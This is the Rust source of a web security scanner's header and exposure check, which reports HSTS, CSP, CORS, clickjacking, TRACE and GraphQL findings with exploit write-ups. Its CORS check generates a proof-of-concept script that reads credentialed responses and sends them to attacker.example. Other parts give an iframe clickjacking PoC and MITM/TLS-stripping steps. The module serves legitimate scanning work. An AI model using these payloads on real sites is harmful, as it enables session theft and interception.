use super::*;

pub struct HeaderCheck;
#[async_trait]
impl ExposureCheck for HeaderCheck {
    async fn run(
        &self,
        context: &CheckContext<'_>,
        transport: &dyn Transport,
    ) -> Vec<CheckFinding> {
        let mut findings = Vec::new();
        let root = context.root;
        let base = format!("{}/", context.base_url.trim_end_matches('/'));

        let hsts = header(&root.headers, "strict-transport-security");
        let csp = header(&root.headers, "content-security-policy");
        let frame = header(&root.headers, "x-frame-options");

        if base.starts_with("https://") && hsts.is_none() {
            findings.push(
                header_finding(
                    Severity::Low,
                    "Missing Strict-Transport-Security",
                    "strict-transport-security",
                    "HSTS header absent on an HTTPS response",
                    &base,
                )
                .out_of_scope("Missing security header"),
            );
        }
        if let Some(hsts) = hsts {
            for issue in hsts_issues(hsts) {
                findings.push(
                    CheckFinding {
                        kind: FindingKind::Misconfig,
                        severity: issue.severity,
                        confidence: Confidence::Confirmed,
                        title: issue.title.to_string(),
                        url: base.clone(),
                        detail: serde_json::json!({
                            "check": "hsts",
                            "header": "strict-transport-security",
                            "value": hsts,
                        }),
                        validation: Some(ValidationResult::confirmed(
                            ValidationMethod::Structural,
                            issue.reason,
                        )),
                    }
                    .with_exploit(
                        Exploit::new(
                            issue.impact,
                            Proof::HeaderPresent {
                                header: "strict-transport-security".to_string(),
                                value: hsts.to_string(),
                            },
                        )
                        .steps(&[
                            "Place a MITM on the victim's network",
                            "Downgrade the first request or a subdomain request to HTTP",
                        ]),
                    ),
                );
            }
        }
        if csp.is_none() {
            findings.push(
                header_finding(
                    Severity::Info,
                    "Missing Content-Security-Policy",
                    "content-security-policy",
                    "CSP header absent",
                    &base,
                )
                .out_of_scope("Missing security header"),
            );
        } else if let Some(csp) = csp {
            for issue in csp_issues(csp) {
                findings.push(
                    CheckFinding {
                        kind: FindingKind::Misconfig,
                        severity: issue.severity,
                        confidence: Confidence::Confirmed,
                        title: issue.title.to_string(),
                        url: base.clone(),
                        detail: serde_json::json!({
                            "check": "csp",
                            "header": "content-security-policy",
                            "value": csp,
                            "directive": issue.directive,
                        }),
                        validation: Some(ValidationResult::confirmed(
                            ValidationMethod::Structural,
                            issue.reason,
                        )),
                    }
                    .with_exploit(
                        Exploit::new(
                            issue.impact,
                            Proof::HeaderPresent {
                                header: "content-security-policy".to_string(),
                                value: csp.to_string(),
                            },
                        )
                        .steps(&[
                            "Find an HTML injection or script sink the page trusts",
                            "The weak directive lets the injected script or object run",
                        ]),
                    ),
                );
            }
        }
        let csp_has_frame_ancestors = csp
            .map(|value| value.to_ascii_lowercase().contains("frame-ancestors"))
            .unwrap_or(false);
        if frame.is_none() && !csp_has_frame_ancestors {
            findings.push(
                header_finding(
                    Severity::Low,
                    "Missing clickjacking protection",
                    "x-frame-options",
                    "Neither X-Frame-Options nor CSP frame-ancestors is set",
                    &base,
                )
                .out_of_scope("Clickjacking on a non-sensitive page"),
            );
        }
        if let Some(server) = header(&root.headers, "server") {
            let mut finding = header_finding(
                Severity::Info,
                "Server header disclosed",
                "server",
                server,
                &base,
            );
            if context.profile.header_is_edge(server)
                || context.profile.fronted.as_deref() == Some("f5")
                || server.contains("bigip")
            {
                finding = finding.note();
            } else {
                finding = finding.out_of_scope("Technology fingerprint");
            }
            findings.push(finding);
        }
        for (name, title) in [
            (
                "cross-origin-opener-policy",
                "Missing Cross-Origin-Opener-Policy",
            ),
            (
                "cross-origin-resource-policy",
                "Missing Cross-Origin-Resource-Policy",
            ),
            (
                "cross-origin-embedder-policy",
                "Missing Cross-Origin-Embedder-Policy",
            ),
        ] {
            if header(&root.headers, name).is_none() {
                findings.push(
                    header_finding(
                        Severity::Info,
                        title,
                        name,
                        "Cross-origin isolation header absent",
                        &base,
                    )
                    .out_of_scope("Missing security header"),
                );
            }
        }
        if let Some(policy) = header(&root.headers, "permissions-policy") {
            for directive in permission_wildcards(policy) {
                findings.push(CheckFinding {
                    kind: FindingKind::Misconfig,
                    severity: Severity::Low,
                    confidence: Confidence::Confirmed,
                    title: format!("Permissions-Policy allows wildcard {}", directive),
                    url: base.clone(),
                    detail: serde_json::json!({
                        "check": "permissions-policy",
                        "header": "permissions-policy",
                        "value": policy,
                        "directive": directive,
                    }),
                    validation: Some(ValidationResult::confirmed(
                        ValidationMethod::Structural,
                        "Permissions-Policy grants a sensitive feature to all origins",
                    )),
                });
            }
        }
        if let Some(xss) = header(&root.headers, "x-xss-protection") {
            findings.push(
                header_finding(
                    Severity::Info,
                    "Legacy X-XSS-Protection header present",
                    "x-xss-protection",
                    xss,
                    &base,
                )
                .note(),
            );
        }
        if context.profile.fronted.as_deref() == Some("f5") {
            findings.push(
                CheckFinding {
                    kind: FindingKind::Exposure,
                    severity: Severity::Info,
                    confidence: Confidence::Confirmed,
                    title: "F5 BIG-IP edge detected".to_string(),
                    url: base.clone(),
                    detail: serde_json::json!({
                        "check": "fingerprint",
                        "waf": "f5",
                        "signals": ["bigipserver cookie", "TS cookie"],
                    }),
                    validation: Some(ValidationResult::confirmed(
                        ValidationMethod::Structural,
                        "F5 BIG-IP affinity or ASM cookie set by the edge",
                    )),
                }
                .note(),
            );
        }
        let root_text = String::from_utf8_lossy(&root.body);
        if let Some(deployment) = nextjs_deployment(&root.headers, &root_text) {
            findings.push(
                CheckFinding {
                    kind: FindingKind::Exposure,
                    severity: Severity::Info,
                    confidence: Confidence::Confirmed,
                    title: "Next.js deployment metadata exposed".to_string(),
                    url: base.clone(),
                    detail: serde_json::json!({
                        "check": "fingerprint",
                        "framework": "nextjs",
                        "deployment_id": deployment,
                    }),
                    validation: Some(ValidationResult::confirmed(
                        ValidationMethod::Structural,
                        "Next.js headers or build-id query parameter in the HTML",
                    )),
                }
                .note(),
            );
        }
        if let Some(powered) = header(&root.headers, "x-powered-by") {
            findings.push(
                header_finding(
                    Severity::Info,
                    "X-Powered-By disclosed",
                    "x-powered-by",
                    powered,
                    &base,
                )
                .out_of_scope("Technology fingerprint"),
            );
        }

        if let Some(finding) = cors_probe(context, transport, &base).await {
            findings.push(finding);
        }
        if let Some(finding) = trace_probe(context, transport, &base).await {
            findings.push(finding);
        }
        if let Some(finding) = graphql_probe(context, transport).await {
            findings.push(finding);
        }
        if let Some(finding) = security_txt_probe(context, transport).await {
            findings.push(finding);
        }
        if let Some(finding) = plain_http_compare(context, transport, &base).await {
            findings.push(finding);
        }

        findings
    }
}

struct HstsIssue {
    title: &'static str,
    severity: Severity,
    reason: &'static str,
    impact: &'static str,
}

fn hsts_issues(value: &str) -> Vec<HstsIssue> {
    let lower = value.to_ascii_lowercase();
    let mut max_age: Option<u64> = None;
    let mut include_subdomains = false;
    let mut preload = false;
    for part in lower.split(';') {
        let part = part.trim();
        if let Some(age) = part.strip_prefix("max-age=") {
            max_age = age.trim().parse::<u64>().ok();
        } else if part == "includesubdomains" {
            include_subdomains = true;
        } else if part == "preload" {
            preload = true;
        }
    }
    let mut issues = Vec::new();
    if max_age.is_none_or(|age| age < 15_552_000) {
        issues.push(HstsIssue {
            title: "HSTS max-age is weak",
            severity: Severity::Low,
            reason: "HSTS max-age is missing or below 15552000 seconds",
            impact: "The browser forgets HSTS quickly, leaving a longer window for first-visit SSL stripping",
        });
    }
    if !include_subdomains {
        issues.push(HstsIssue {
            title: "HSTS missing includeSubDomains",
            severity: Severity::Low,
            reason: "HSTS omits includeSubDomains",
            impact: "Subdomains can still be reached over plaintext HTTP and strip TLS or set cookies",
        });
    }
    if !preload {
        issues.push(HstsIssue {
            title: "HSTS missing preload",
            severity: Severity::Info,
            reason: "HSTS omits preload",
            impact: "First-time visitors can still be downgraded before the HSTS policy is cached",
        });
    }
    issues
}

fn permission_wildcards(value: &str) -> Vec<String> {
    let mut directives = Vec::new();
    for part in value.split(',') {
        let Some((feature, allowlist)) = part.trim().split_once('=') else {
            continue;
        };
        let feature = feature.trim().to_ascii_lowercase();
        if matches!(
            feature.as_str(),
            "camera" | "microphone" | "geolocation" | "payment" | "usb"
        ) && allowlist.trim() == "*"
        {
            directives.push(feature);
        }
    }
    directives
}

fn nextjs_deployment(headers: &[(String, String)], body: &str) -> Option<String> {
    let is_next = headers.iter().any(|(name, _)| {
        name.eq_ignore_ascii_case("x-nextjs-cache")
            || name.eq_ignore_ascii_case("x-nextjs-prerender")
            || name.eq_ignore_ascii_case("x-nextjs-stale-time")
    }) || body.contains("/_next/static/");
    if !is_next {
        return None;
    }
    let marker = "dpl=";
    if let Some(index) = body.find(marker) {
        let id: String = body[index + marker.len()..]
            .chars()
            .take_while(|c| c.is_ascii_alphanumeric() || *c == '-' || *c == '_')
            .collect();
        if !id.is_empty() {
            return Some(id);
        }
    }
    Some("unknown".to_string())
}

async fn security_txt_probe(
    context: &CheckContext<'_>,
    transport: &dyn Transport,
) -> Option<CheckFinding> {
    let origin = context
        .base_url
        .split_once("://")
        .map(|(scheme, rest)| format!("{scheme}://{}", rest.split('/').next().unwrap_or(rest)))
        .unwrap_or_else(|| context.base_url.trim_end_matches('/').to_string());
    let mut answered = false;
    for path in ["/.well-known/security.txt", "/security.txt"] {
        let request = FetchRequest {
            method: crate::domain::web::ports::HttpMethod::Get,
            body: None,
            url: format!("{origin}{path}"),
            timeout: context.timeout,
            max_body: context.max_body,
            headers: context.headers.to_vec(),
        };
        let Ok(response) = transport.fetch(&request).await else {
            continue;
        };
        answered = true;
        if response.status == 200 && String::from_utf8_lossy(&response.body).contains("Contact:") {
            return None;
        }
    }
    if !answered {
        return None;
    }
    Some(
        CheckFinding {
            kind: FindingKind::Exposure,
            severity: Severity::Info,
            confidence: Confidence::Confirmed,
            title: "security.txt missing".to_string(),
            url: format!("{origin}/.well-known/security.txt"),
            detail: serde_json::json!({
                "check": "security-txt",
                "paths": ["/.well-known/security.txt", "/security.txt"],
            }),
            validation: Some(ValidationResult::confirmed(
                ValidationMethod::Structural,
                "neither security.txt path served a Contact field",
            )),
        }
        .note(),
    )
}

async fn cors_probe(
    context: &CheckContext<'_>,
    transport: &dyn Transport,
    base: &str,
) -> Option<CheckFinding> {
    let origin = "https://creed-cors.invalid";
    let mut headers = context.headers.to_vec();
    headers.push(("Origin".to_string(), origin.to_string()));
    let request = FetchRequest {
        method: crate::domain::web::ports::HttpMethod::Get,
        body: None,
        url: base.to_string(),
        timeout: context.timeout,
        max_body: context.max_body,
        headers,
    };
    let response = transport.fetch(&request).await.ok()?;
    let allow_origin = header(&response.headers, "access-control-allow-origin")?;
    let credentials = header(&response.headers, "access-control-allow-credentials")
        .is_some_and(|value| value.eq_ignore_ascii_case("true"));

    let (severity, title) = if credentials && (allow_origin == "*" || allow_origin == origin) {
        (
            Severity::High,
            "CORS allows credentialed cross-origin reads",
        )
    } else if allow_origin == origin {
        (Severity::Medium, "CORS reflects arbitrary origins")
    } else if allow_origin == "*" {
        (Severity::Low, "CORS allows any origin")
    } else {
        return None;
    };

    let finding = CheckFinding {
            kind: FindingKind::Misconfig,
            severity,
            confidence: Confidence::Confirmed,
            title: title.to_string(),
            url: base.to_string(),
            detail: serde_json::json!({
                "check": "cors",
                "allow_origin": allow_origin,
                "allow_credentials": credentials,
            }),
            validation: Some(ValidationResult::confirmed(
                ValidationMethod::Structural,
                "probe origin reflected in CORS response",
            )),
        }
        .with_exploit(
            Exploit::new(
                if credentials {
                    "Any website can read authenticated responses; a victim visiting an attacker page leaks their session data"
                } else {
                    "Any website can read this response cross-origin; useful for enumeration and data scraping"
                },
                Proof::CorsReflected,
            )
            .curl(format!(
                "curl -s -D- -H 'Origin: {origin}' '{}'",
                base.trim_end_matches('/')
            ))
            .poc(format!(
                "<script>fetch('{}',{{credentials:'include'}}).then(r=>r.text()).then(t=>fetch('https://attacker.example/?d='+encodeURIComponent(t)))</script>",
                base.trim_end_matches('/')
            ))
            .steps(&[
                "Host the PoC on a domain you control",
                "A logged-in victim opens it; the browser sends their cookies cross-origin",
                "The response is exfiltrated to your collector",
            ]),
        );
    let finding = if !credentials && allow_origin == "*" {
        finding.note()
    } else {
        finding
    };
    Some(finding)
}

async fn trace_probe(
    context: &CheckContext<'_>,
    transport: &dyn Transport,
    base: &str,
) -> Option<CheckFinding> {
    let request = FetchRequest {
        method: crate::domain::web::ports::HttpMethod::Trace,
        body: None,
        url: base.to_string(),
        timeout: context.timeout,
        max_body: context.max_body,
        headers: context.headers.to_vec(),
    };
    let response = transport.fetch(&request).await.ok()?;
    let body = String::from_utf8_lossy(&response.body);
    if response.status != 200 || !body.contains("TRACE /") {
        return None;
    }

    Some(CheckFinding {
        kind: FindingKind::Misconfig,
        severity: Severity::Medium,
        confidence: Confidence::Confirmed,
        title: "HTTP TRACE is enabled".to_string(),
        url: base.to_string(),
        detail: serde_json::json!({"check": "trace", "status": response.status}),
        validation: Some(ValidationResult::confirmed(
            ValidationMethod::Structural,
            "TRACE echo returned",
        )),
    })
}

const GRAPHQL_PATHS: &[&str] = &["/graphql", "/api/graphql", "/v1/graphql"];

async fn graphql_probe(
    context: &CheckContext<'_>,
    transport: &dyn Transport,
) -> Option<CheckFinding> {
    let body = r#"{"query":"query{__schema{queryType{name}}}"}"#;
    for path in GRAPHQL_PATHS {
        let url = format!("{}{}", context.base_url.trim_end_matches('/'), path);
        let mut headers = context.headers.to_vec();
        headers.push(("Content-Type".to_string(), "application/json".to_string()));
        let request = FetchRequest {
            method: crate::domain::web::ports::HttpMethod::Post,
            body: Some(body.to_string()),
            url: url.clone(),
            timeout: context.timeout,
            max_body: context.max_body,
            headers,
        };
        let Ok(response) = transport.fetch(&request).await else {
            continue;
        };
        if response.status != 200 {
            continue;
        }
        let text = String::from_utf8_lossy(&response.body);
        if !text.contains("\"__schema\"") || !text.contains("queryType") {
            continue;
        }
        return Some(CheckFinding {
            kind: FindingKind::Exposure,
            severity: Severity::Medium,
            confidence: Confidence::Confirmed,
            title: "GraphQL introspection enabled".to_string(),
            url,
            detail: serde_json::json!({"check": "graphql", "path": path}),
            validation: Some(ValidationResult::confirmed(
                ValidationMethod::Structural,
                "introspection query returned __schema",
            )),
        });
    }
    None
}

struct CspIssue {
    title: &'static str,
    severity: Severity,
    directive: String,
    reason: &'static str,
    impact: &'static str,
}

fn csp_issues(csp: &str) -> Vec<CspIssue> {
    let mut directives: std::collections::HashMap<String, Vec<String>> =
        std::collections::HashMap::new();
    for part in csp.split(';') {
        let mut tokens = part.split_whitespace();
        let Some(name) = tokens.next() else {
            continue;
        };
        directives.insert(
            name.to_ascii_lowercase(),
            tokens.map(|token| token.to_ascii_lowercase()).collect(),
        );
    }
    let default = directives.get("default-src");
    let script = directives.get("script-src").or(default);
    let mut issues = Vec::new();

    if let Some(tokens) = script {
        let has_nonce_or_hash = tokens.iter().any(|t| {
            ["'nonce-", "'sha256-", "'sha384-", "'sha512-"]
                .iter()
                .any(|prefix| t.starts_with(prefix))
        });
        if !has_nonce_or_hash && tokens.iter().any(|t| t == "'unsafe-inline'") {
            issues.push(CspIssue {
                title: "Content-Security-Policy allows inline scripts",
                severity: Severity::Low,
                directive: "script-src".to_string(),
                reason: "script-src permits 'unsafe-inline' without a nonce or hash",
                impact: "An injected inline script executes despite CSP, so any HTML injection becomes script execution",
            });
        }
        if tokens.iter().any(|t| t == "'unsafe-eval'") {
            issues.push(CspIssue {
                title: "Content-Security-Policy allows 'unsafe-eval'",
                severity: Severity::Low,
                directive: "script-src".to_string(),
                reason: "script-src permits 'unsafe-eval'",
                impact: "Injected strings can be evaluated as code, turning DOM XSS sinks into script execution",
            });
        }
        let broad = tokens.iter().any(|t| {
            matches!(t.as_str(), "*" | "http:" | "https:" | "data:") || t.starts_with("http://")
        });
        if broad {
            issues.push(CspIssue {
                title: "Content-Security-Policy uses broad script sources",
                severity: Severity::Low,
                directive: "script-src".to_string(),
                reason: "script-src allows wildcard, scheme, data:, or plaintext origins",
                impact: "An attacker can load script from an arbitrary or plaintext origin the policy fails to restrict",
            });
        }
    }

    let object = directives.get("object-src").or(default);
    if !object.is_some_and(|tokens| tokens.iter().any(|t| t == "'none'")) {
        issues.push(CspIssue {
            title: "Content-Security-Policy allows object embeds",
            severity: Severity::Info,
            directive: "object-src".to_string(),
            reason: "object-src does not resolve to 'none'",
            impact: "Plugin or object embeds from allowed or inherited sources can execute attacker-controlled content",
        });
    }
    let base_uri = directives.get("base-uri");
    let base_restricted = base_uri.is_some_and(|tokens| {
        !tokens.is_empty()
            && tokens.iter().all(|t| {
                !matches!(t.as_str(), "*" | "http:" | "https:" | "data:") && !t.starts_with("http")
            })
    });
    if !base_restricted {
        issues.push(CspIssue {
            title: "Content-Security-Policy does not restrict base-uri",
            severity: Severity::Info,
            directive: "base-uri".to_string(),
            reason: "base-uri is absent or allows broad sources",
            impact: "An injected <base> tag can redirect relative script URLs to an attacker origin",
        });
    }
    issues
}

fn header_finding(
    severity: Severity,
    title: &str,
    header: &str,
    detail: &str,
    base: &str,
) -> CheckFinding {
    let exploit = match header {
        "strict-transport-security" => Exploit::new(
            "Without HSTS a network attacker can downgrade the first request to HTTP and strip TLS",
            Proof::HeaderAbsent {
                header: header.to_string(),
            },
        )
        .steps(&[
            "Place a MITM on the victim's network (rogue Wi-Fi, ARP spoof)",
            "Serve an HTTP 301 to your own TLS endpoint on the first visit",
            "Capture or alter traffic the browser believes is secure",
        ]),
        "content-security-policy" => Exploit::new(
            "Without CSP, any injected script runs unrestricted; a single XSS sink becomes full account takeover",
            Proof::HeaderAbsent {
                header: header.to_string(),
            },
        )
        .steps(&[
            "Find any HTML injection or XSS sink on the page",
            "Inject a script that reads cookies/DOM and exfiltrates it",
        ]),
        "x-frame-options" => Exploit::new(
            "The page can be framed by any site, enabling clickjacking of its buttons and forms",
            Proof::HeaderAbsent {
                header: header.to_string(),
            },
        )
        .poc(format!(
            "<iframe src=\"{}\" style=\"opacity:0;position:absolute;top:0;left:0;width:100%;height:100%\"></iframe>",
            base.trim_end_matches('/')
        ))
        .steps(&[
            "Embed the target in a transparent iframe over a decoy button",
            "Trick the victim into clicking the overlaid action",
        ]),
        _ => Exploit::new(
            "Server fingerprint helps an attacker pick version-specific exploits",
            Proof::HeaderPresent {
                header: header.to_string(),
                value: detail.to_string(),
            },
        )
        .curl(format!("curl -s -D- '{}' | grep -i '{}'", base.trim_end_matches('/'), header)),
    };

    CheckFinding {
        kind: FindingKind::Misconfig,
        severity,
        confidence: Confidence::Confirmed,
        title: title.to_string(),
        url: base.to_string(),
        detail: serde_json::json!({
            "check": "header",
            "header": header,
            "value": detail,
        }),
        validation: Some(ValidationResult::confirmed(
            ValidationMethod::Structural,
            format!("{} response header", header),
        )),
    }
    .with_exploit(exploit)
}

async fn plain_http_compare(
    context: &CheckContext<'_>,
    transport: &dyn Transport,
    base: &str,
) -> Option<CheckFinding> {
    let rest = base.strip_prefix("https://")?;
    let host = rest.split('/').next().unwrap_or(rest);
    let url = format!("http://{host}/");
    let request = FetchRequest {
        method: crate::domain::web::ports::HttpMethod::Get,
        body: None,
        url: url.clone(),
        timeout: context.timeout,
        max_body: context.max_body,
        headers: context.headers.to_vec(),
    };
    let response = transport.fetch(&request).await.ok()?;
    let plain_server = header(&response.headers, "server");
    let https_server = header(&context.root.headers, "server");
    if plain_server == https_server || plain_server.is_none() {
        return None;
    }
    let plain_body = String::from_utf8_lossy(&response.body);
    let plain_waf = crate::domain::web::checks::fingerprint_waf(&response.headers, &plain_body);
    Some(
        CheckFinding {
            kind: FindingKind::Exposure,
            severity: Severity::Info,
            confidence: Confidence::Confirmed,
            title: "HTTP:80 fingerprint differs from HTTPS".to_string(),
            url,
            detail: serde_json::json!({
                "check": "plain-http",
                "status": response.status,
                "https_server": https_server,
                "http_server": plain_server,
                "http_waf": plain_waf,
            }),
            validation: Some(ValidationResult::confirmed(
                ValidationMethod::Structural,
                "plain HTTP response exposes a different server or edge fingerprint",
            )),
        }
        .note(),
    )
}
